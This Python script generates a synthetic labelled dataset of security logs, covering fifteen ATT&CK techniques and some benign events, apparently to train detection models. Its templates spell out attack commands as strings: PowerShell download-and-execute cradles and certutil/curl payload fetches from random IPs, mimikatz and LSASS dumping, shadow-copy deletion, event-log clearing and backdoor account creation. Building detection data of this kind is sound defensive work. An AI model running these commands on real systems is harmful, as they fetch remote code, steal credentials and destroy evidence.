import random
import csv
import os
from datetime import datetime, timedelta

# ── Randomization helpers ──────────────────────────────────────────────────────
def rand_ip():
    return f"{random.randint(10,192)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"

def rand_user():
    return random.choice(["admin","john.doe","svc_account","SYSTEM","guest","alice","bob","svc_sql","backupuser"])

def rand_path():
    return random.choice([
        r"C:\Users\Public\temp.exe",
        r"C:\Windows\Temp\payload.ps1",
        r"C:\ProgramData\update.exe",
        r"/tmp/shell.sh",
        r"/var/tmp/.hidden",
        r"C:\Users\admin\AppData\Roaming\malware.dll"
    ])

def rand_hash():
    return ''.join(random.choices('abcdef0123456789', k=64))

def rand_port():
    return random.choice([443, 80, 4444, 8080, 1337, 22, 3389, 53])

def rand_time():
    base = datetime(2024, 1, 1, 8, 0, 0)
    delta = timedelta(minutes=random.randint(0, 60*16))
    return (base + delta).strftime("%Y-%m-%dT%H:%M:%S")

# ── Technique templates ────────────────────────────────────────────────────────
TECHNIQUES = {
    "T1059.001": {
        "name": "PowerShell",
        "tactic": "Execution",
        "templates": [
            lambda: f"{rand_time()} powershell.exe -EncodedCommand {rand_hash()[:32]}",
            lambda: f"{rand_time()} powershell -nop -w hidden -exec bypass -c IEX(New-Object Net.WebClient).DownloadString('http://{rand_ip()}/stage')",
            lambda: f"{rand_time()} Process created: powershell.exe -ExecutionPolicy Bypass -File {rand_path()}",
            lambda: f"{rand_time()} CMD: powershell -enc {rand_hash()[:24]}==",
            lambda: f"{rand_time()} powershell.exe -WindowStyle Hidden -NonInteractive -Command \"Start-Process '{rand_path()}'\"",
            lambda: f"powershell -enc suspicious command",
            lambda: f"powershell bypass execution detected",
            lambda: f"encoded powershell command detected",
            lambda: f"powershell hidden window execution",
            lambda: f"powershell iex invoke-expression detected",
            lambda: f"{rand_time()} powershell -enc {rand_hash()[:16]}",
            lambda: f"{rand_time()} powershell -noprofile -executionpolicy bypass",
            lambda: f"suspicious powershell execution by {rand_user()}",
        ]
    },
    "T1003.001": {
        "name": "LSASS Memory",
        "tactic": "Credential Access",
        "templates": [
            lambda: f"{rand_time()} sekurlsa::logonpasswords executed by {rand_user()}",
            lambda: f"{rand_time()} mimikatz.exe privilege::debug",
            lambda: f"{rand_time()} Access to lsass.exe memory by {rand_user()} PID:{random.randint(1000,9999)}",
            lambda: f"{rand_time()} procdump.exe -ma lsass.exe {rand_path()}",
            lambda: f"{rand_time()} rundll32.exe C:\\windows\\System32\\comsvcs.dll MiniDump {random.randint(400,900)} {rand_path()} full",
            lambda: f"mimikatz detected on host",
            lambda: f"sekurlsa executed on system",
            lambda: f"lsass memory access attempt detected",
            lambda: f"credential dump via mimikatz",
            lambda: f"lsass dump attempt by {rand_user()}",
            lambda: f"mimikatz privilege debug sekurlsa",
            lambda: f"lsadump detected credential harvesting",
            lambda: f"procdump targeting lsass process",
        ]
    },
    "T1110.001": {
        "name": "Password Spraying",
        "tactic": "Credential Access",
        "templates": [
            lambda: f"{rand_time()} Failed login: user={rand_user()} src={rand_ip()} attempt={random.randint(5,50)}",
            lambda: f"{rand_time()} Multiple failed authentications from {rand_ip()} targeting {rand_user()}",
            lambda: f"{rand_time()} EventID 4625 - Logon failure: {rand_user()} from {rand_ip()}",
            lambda: f"{rand_time()} brute force detected: {random.randint(10,200)} attempts in 60s from {rand_ip()}",
            lambda: f"{rand_time()} Auth failure spray pattern: single IP {rand_ip()} multiple accounts",
            lambda: f"brute force attack detected",
            lambda: f"password spray attempt detected",
            lambda: f"multiple failed login attempts",
            lambda: f"authentication failure brute force",
            lambda: f"repeated logon failures from single source",
            lambda: f"account lockout triggered by spray",
            lambda: f"failed authentication spray pattern",
            lambda: f"eventid 4625 multiple accounts failed",
        ]
    },
    "T1547.001": {
        "name": "Registry Run Keys",
        "tactic": "Persistence",
        "templates": [
            lambda: f"{rand_time()} Registry modified: HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run → {rand_path()}",
            lambda: f"{rand_time()} New Run key added by {rand_user()}: HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\updater = {rand_path()}",
            lambda: f"{rand_time()} reg.exe add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v svchost /t REG_SZ /d {rand_path()}",
            lambda: f"{rand_time()} Autorun entry created at HKLM\\Run pointing to {rand_path()}",
            lambda: f"{rand_time()} EventID 13 - Registry value set: \\REGISTRY\\USER\\Run\\{rand_user()} = {rand_path()}",
            lambda: f"registry run key persistence detected",
            lambda: f"autorun registry key modified",
            lambda: f"hkcu run key added for persistence",
            lambda: f"hklm currentversion run key modified",
            lambda: f"registry persistence via run key",
            lambda: f"new autorun entry created in registry",
            lambda: f"reg.exe adding run key persistence",
            lambda: f"startup registry key modified by {rand_user()}",
        ]
    },
    "T1053.005": {
        "name": "Scheduled Task",
        "tactic": "Persistence",
        "templates": [
            lambda: f"{rand_time()} schtasks /create /tn updater /tr {rand_path()} /sc onlogon /ru SYSTEM",
            lambda: f"{rand_time()} New scheduled task created: {rand_user()} - runs {rand_path()} at startup",
            lambda: f"{rand_time()} EventID 4698 - Scheduled task created by {rand_user()}: {rand_path()}",
            lambda: f"{rand_time()} Task Scheduler: new task registered pointing to {rand_path()}",
            lambda: f"{rand_time()} schtasks.exe /create /sc minute /mo 5 /tn sys_update /tr {rand_path()}",
            lambda: f"scheduled task created for persistence",
            lambda: f"schtasks create detected",
            lambda: f"new scheduled task registered by {rand_user()}",
            lambda: f"eventid 4698 scheduled task creation",
            lambda: f"task scheduler persistence mechanism",
            lambda: f"malicious scheduled task created",
            lambda: f"schtasks onlogon persistence detected",
            lambda: f"scheduled task running at system startup",
        ]
    },
    "T1105": {
        "name": "Ingress Tool Transfer",
        "tactic": "Command and Control",
        "templates": [
            lambda: f"{rand_time()} certutil.exe -urlcache -split -f http://{rand_ip()}/payload {rand_path()}",
            lambda: f"{rand_time()} bitsadmin /transfer job http://{rand_ip()}/update.exe {rand_path()}",
            lambda: f"{rand_time()} wget http://{rand_ip()}/shell.sh -O {rand_path()}",
            lambda: f"{rand_time()} curl -o {rand_path()} http://{rand_ip()}/stage2",
            lambda: f"{rand_time()} Invoke-WebRequest -Uri http://{rand_ip()}/payload -OutFile {rand_path()}",
            lambda: f"certutil urlcache download detected",
            lambda: f"bitsadmin transfer tool download",
            lambda: f"wget curl payload download detected",
            lambda: f"invoke-webrequest downloading payload",
            lambda: f"certutil downloading remote file",
            lambda: f"tool ingress via certutil detected",
            lambda: f"bitsadmin used to transfer malicious file",
            lambda: f"remote payload downloaded via curl",
        ]
    },
    "T1071.001": {
        "name": "Web Protocols C2",
        "tactic": "Command and Control",
        "templates": [
            lambda: f"{rand_time()} Outbound HTTP to {rand_ip()}:{rand_port()} from {rand_user()} process=beacon.exe",
            lambda: f"{rand_time()} Suspicious C2 beacon: regular interval requests to {rand_ip()} every 60s",
            lambda: f"{rand_time()} DNS query for suspicious domain from {rand_ip()} process=svchost.exe",
            lambda: f"{rand_time()} HTTP POST to {rand_ip()}:{rand_port()}/gate.php with encoded body",
            lambda: f"{rand_time()} Cobalt Strike beacon pattern detected: {rand_ip()} → {rand_ip()}:{rand_port()}",
            lambda: f"cobalt strike beacon detected",
            lambda: f"c2 beacon regular interval detected",
            lambda: f"command and control web protocol",
            lambda: f"suspicious outbound beacon traffic",
            lambda: f"c2 channel via http detected",
            lambda: f"beacon sleep pattern detected",
            lambda: f"cobaltstrike c2 communication",
            lambda: f"http c2 beacon to remote host",
        ]
    },
    "T1486": {
        "name": "Data Encrypted for Impact",
        "tactic": "Impact",
        "templates": [
            lambda: f"{rand_time()} Mass file rename detected: .docx → .locked by {rand_user()}",
            lambda: f"{rand_time()} Ransomware indicator: vssadmin delete shadows /all /quiet",
            lambda: f"{rand_time()} {random.randint(500,5000)} files encrypted in 30s by process {rand_path()}",
            lambda: f"{rand_time()} bcdedit /set {{default}} recoveryenabled No executed by {rand_user()}",
            lambda: f"{rand_time()} README_DECRYPT.txt dropped in {random.randint(10,100)} directories",
            lambda: f"files encrypted by ransomware",
            lambda: f"vssadmin delete shadows ransomware",
            lambda: f"ransomware activity mass file encryption",
            lambda: f"data encrypted for impact detected",
            lambda: f"ransom note dropped readme decrypt",
            lambda: f"locked file extension ransomware",
            lambda: f"mass file rename encryption detected",
            lambda: f"ransomware bcdedit recovery disabled",
        ]
    },
    "T1082": {
        "name": "System Information Discovery",
        "tactic": "Discovery",
        "templates": [
            lambda: f"{rand_time()} systeminfo executed by {rand_user()} on host WORKSTATION-{random.randint(1,99)}",
            lambda: f"{rand_time()} whoami /all run by {rand_user()}",
            lambda: f"{rand_time()} hostname && ipconfig /all executed from {rand_ip()}",
            lambda: f"{rand_time()} uname -a executed by {rand_user()} on {rand_ip()}",
            lambda: f"{rand_time()} Get-ComputerInfo executed via PowerShell by {rand_user()}",
            lambda: f"systeminfo command executed post exploitation",
            lambda: f"whoami run by attacker",
            lambda: f"system information discovery detected",
            lambda: f"ipconfig systeminfo enumeration",
            lambda: f"host enumeration via systeminfo",
            lambda: f"whoami priv system discovery",
            lambda: f"get-computerinfo powershell discovery",
            lambda: f"uname system info gathered by attacker",
        ]
    },
    "T1021.001": {
        "name": "Remote Desktop Protocol",
        "tactic": "Lateral Movement",
        "templates": [
            lambda: f"{rand_time()} RDP login: {rand_user()} from {rand_ip()} to WORKSTATION-{random.randint(1,50)}",
            lambda: f"{rand_time()} EventID 4624 Type 10 - Remote interactive logon {rand_user()} src={rand_ip()}",
            lambda: f"{rand_time()} mstsc.exe /v:{rand_ip()} launched by {rand_user()}",
            lambda: f"{rand_time()} RDP session opened: src={rand_ip()} dst={rand_ip()} user={rand_user()}",
            lambda: f"{rand_time()} Unusual RDP: off-hours login {rand_user()} from external {rand_ip()}",
            lambda: f"rdp lateral movement detected",
            lambda: f"remote desktop protocol abuse",
            lambda: f"mstsc rdp session suspicious",
            lambda: f"eventid 4624 type 10 rdp logon",
            lambda: f"rdp login from external ip",
            lambda: f"unusual rdp off hours login",
            lambda: f"rdp used for lateral movement",
            lambda: f"remote interactive logon via rdp",
        ]
    },
    "T1055": {
        "name": "Process Injection",
        "tactic": "Privilege Escalation",
        "templates": [
            lambda: f"{rand_time()} VirtualAllocEx called by {rand_path()} targeting svchost.exe PID:{random.randint(400,900)}",
            lambda: f"{rand_time()} WriteProcessMemory detected: {rand_user()} injecting into explorer.exe",
            lambda: f"{rand_time()} CreateRemoteThread in lsass.exe by {rand_path()}",
            lambda: f"{rand_time()} Suspicious DLL injection: {rand_path()} → notepad.exe",
            lambda: f"{rand_time()} Process hollowing detected: svchost.exe spawned from {rand_path()}",
            lambda: f"process injection detected",
            lambda: f"dll injection into process",
            lambda: f"createremotethread process injection",
            lambda: f"writeprocessmemory shellcode injection",
            lambda: f"process hollowing detected",
            lambda: f"virtualAllocEx injection technique",
            lambda: f"code injection into svchost",
            lambda: f"dll injected into explorer process",
        ]
    },
    "T1041": {
        "name": "Exfiltration Over C2",
        "tactic": "Exfiltration",
        "templates": [
            lambda: f"{rand_time()} Large outbound transfer: {random.randint(100,9999)}MB to {rand_ip()}:{rand_port()}",
            lambda: f"{rand_time()} Exfil detected: {rand_user()} sending compressed archive to {rand_ip()}",
            lambda: f"{rand_time()} DNS exfiltration pattern: long subdomain queries to {rand_ip()}",
            lambda: f"{rand_time()} Unusual upload volume: {rand_user()} → {rand_ip()} {random.randint(50,500)}MB in 5min",
            lambda: f"{rand_time()} FTP upload to {rand_ip()} of {rand_path()} by {rand_user()}",
            lambda: f"data exfiltration detected over c2",
            lambda: f"large outbound transfer exfiltration",
            lambda: f"exfil compressed archive sent",
            lambda: f"dns exfiltration pattern detected",
            lambda: f"unusual upload volume exfiltration",
            lambda: f"ftp exfiltration to remote host",
            lambda: f"sensitive data exfiltrated over c2 channel",
            lambda: f"outbound exfiltration large data transfer",
        ]
    },
    "T1136.001": {
        "name": "Local Account Creation",
        "tactic": "Persistence",
        "templates": [
            lambda: f"{rand_time()} net user hacker P@ssw0rd! /add executed by {rand_user()}",
            lambda: f"{rand_time()} EventID 4720 - New user account created: backdoor by {rand_user()}",
            lambda: f"{rand_time()} New local account: {rand_user()} added to administrators group",
            lambda: f"{rand_time()} useradd -m -s /bin/bash attacker on {rand_ip()}",
            lambda: f"{rand_time()} net localgroup administrators {rand_user()} /add",
            lambda: f"new local account created backdoor",
            lambda: f"net user add backdoor account",
            lambda: f"eventid 4720 new user account",
            lambda: f"local account creation persistence",
            lambda: f"useradd attacker account created",
            lambda: f"user added to administrators group",
            lambda: f"backdoor account net user add",
            lambda: f"new admin account created by attacker",
        ]
    },
    "T1566.001": {
        "name": "Spearphishing Attachment",
        "tactic": "Initial Access",
        "templates": [
            lambda: f"{rand_time()} Email attachment opened: invoice_{random.randint(1000,9999)}.docm by {rand_user()}",
            lambda: f"{rand_time()} Macro execution from Word document by {rand_user()} spawned {rand_path()}",
            lambda: f"{rand_time()} Suspicious attachment: .iso file opened by {rand_user()} from external email",
            lambda: f"{rand_time()} WINWORD.EXE spawned cmd.exe → {rand_path()} (phishing indicator)",
            lambda: f"{rand_time()} Office macro downloaded payload from {rand_ip()} to {rand_path()}",
            lambda: f"spearphishing attachment opened",
            lambda: f"macro execution from phishing email",
            lambda: f"office macro spawned process",
            lambda: f"phishing attachment docm opened",
            lambda: f"winword spawned cmd phishing",
            lambda: f"spearphishing macro initial access",
            lambda: f"malicious attachment executed macro",
            lambda: f"iso attachment opened phishing",
        ]
    },
    "T1070.001": {
        "name": "Clear Windows Event Logs",
        "tactic": "Defense Evasion",
        "templates": [
            lambda: f"{rand_time()} wevtutil cl Security executed by {rand_user()}",
            lambda: f"{rand_time()} EventID 1102 - Audit log cleared by {rand_user()}",
            lambda: f"{rand_time()} wevtutil el | ForEach {{wevtutil cl $_}} run from {rand_ip()}",
            lambda: f"{rand_time()} Clear-EventLog -LogName Security executed via PowerShell",
            lambda: f"{rand_time()} All Windows event logs cleared by {rand_user()} at {rand_time()}",
            lambda: f"event logs cleared defense evasion",
            lambda: f"wevtutil clear log detected",
            lambda: f"eventid 1102 audit log cleared",
            lambda: f"windows event log deletion",
            lambda: f"clear-eventlog powershell evasion",
            lambda: f"security log cleared by attacker",
            lambda: f"wevtutil cl covering tracks",
            lambda: f"audit log wiped defense evasion",
        ]
    },
}

# ── Benign log templates ───────────────────────────────────────────────────────
BENIGN_TEMPLATES = [
    lambda: f"{rand_time()} User {rand_user()} logged in successfully from {rand_ip()}",
    lambda: f"{rand_time()} Scheduled backup completed successfully on {rand_ip()}",
    lambda: f"{rand_time()} Software update applied: patch KB{random.randint(1000000,9999999)} on WORKSTATION-{random.randint(1,50)}",
    lambda: f"{rand_time()} DNS query: google.com from {rand_ip()}",
    lambda: f"{rand_time()} File accessed: {rand_user()} opened C:\\Users\\{rand_user()}\\Documents\\report.docx",
    lambda: f"{rand_time()} HTTP GET https://microsoft.com from {rand_ip()} status=200",
    lambda: f"{rand_time()} Service started: Windows Defender on WORKSTATION-{random.randint(1,50)}",
    lambda: f"{rand_time()} Firewall rule updated by {rand_user()}",
    lambda: f"{rand_time()} Disk cleanup completed on {rand_ip()}",
    lambda: f"{rand_time()} User {rand_user()} changed password successfully",
    lambda: f"{rand_time()} RDP session closed normally: {rand_user()} from {rand_ip()}",
    lambda: f"{rand_time()} Antivirus scan completed: 0 threats found",
    lambda: f"{rand_time()} Print job submitted by {rand_user()} to PRINTER-01",
    lambda: f"{rand_time()} VPN connected: {rand_user()} from {rand_ip()}",
    lambda: f"{rand_time()} Certificate renewed for domain corp.local",
    lambda: f"normal user login successful",
    lambda: f"backup completed no errors",
    lambda: f"windows defender scan clean",
    lambda: f"routine patch applied successfully",
    lambda: f"user password changed normally",
]

# ── Generator ──────────────────────────────────────────────────────────────────
def add_noise(log_line):
    prefixes = ["alert:", "warning:", "info:", "detected:", "event:", "siem:", "edr:"]
    suffixes = [f"[{rand_ip()}]", f"[pid:{random.randint(100,9999)}]", 
                f"[host:WORKSTATION-{random.randint(1,99)}]", ""]
    if random.random() < 0.3:
        log_line = random.choice(prefixes) + " " + log_line
    if random.random() < 0.2:
        log_line = log_line + " " + random.choice(suffixes)
    return log_line

def generate_dataset(variants_per_technique=667, benign_ratio=0.2, output_path="data/synthetic_logs/logs.csv"):
    os.makedirs(os.path.dirname(output_path), exist_ok=True)
    rows = []

    for tech_id, tech_data in TECHNIQUES.items():
        templates = tech_data["templates"]
        for _ in range(variants_per_technique):
            template = random.choice(templates)
            log_line = add_noise(template())
            rows.append({
                "log_line": log_line,
                "technique_id": tech_id,
                "technique_name": tech_data["name"],
                "tactic": tech_data["tactic"],
                "is_malicious": 1
            })

    benign_count = int(len(rows) * benign_ratio)
    for _ in range(benign_count):
        template = random.choice(BENIGN_TEMPLATES)
        rows.append({
            "log_line": add_noise(template()),
            "technique_id": "BENIGN",
            "technique_name": "Benign",
            "tactic": "None",
            "is_malicious": 0
        })

    random.shuffle(rows)

    with open(output_path, "w", newline="", encoding="utf-8") as f:
        writer = csv.DictWriter(f, fieldnames=["log_line","technique_id","technique_name","tactic","is_malicious"])
        writer.writeheader()
        writer.writerows(rows)

    print(f"Generated {len(rows)} log entries → {output_path}")
    print(f"  Malicious: {sum(1 for r in rows if r['is_malicious']==1)}")
    print(f"  Benign:    {sum(1 for r in rows if r['is_malicious']==0)}")
    print(f"  Techniques: {len(TECHNIQUES)}")

if __name__ == "__main__":
    generate_dataset(variants_per_technique=667, benign_ratio=0.2)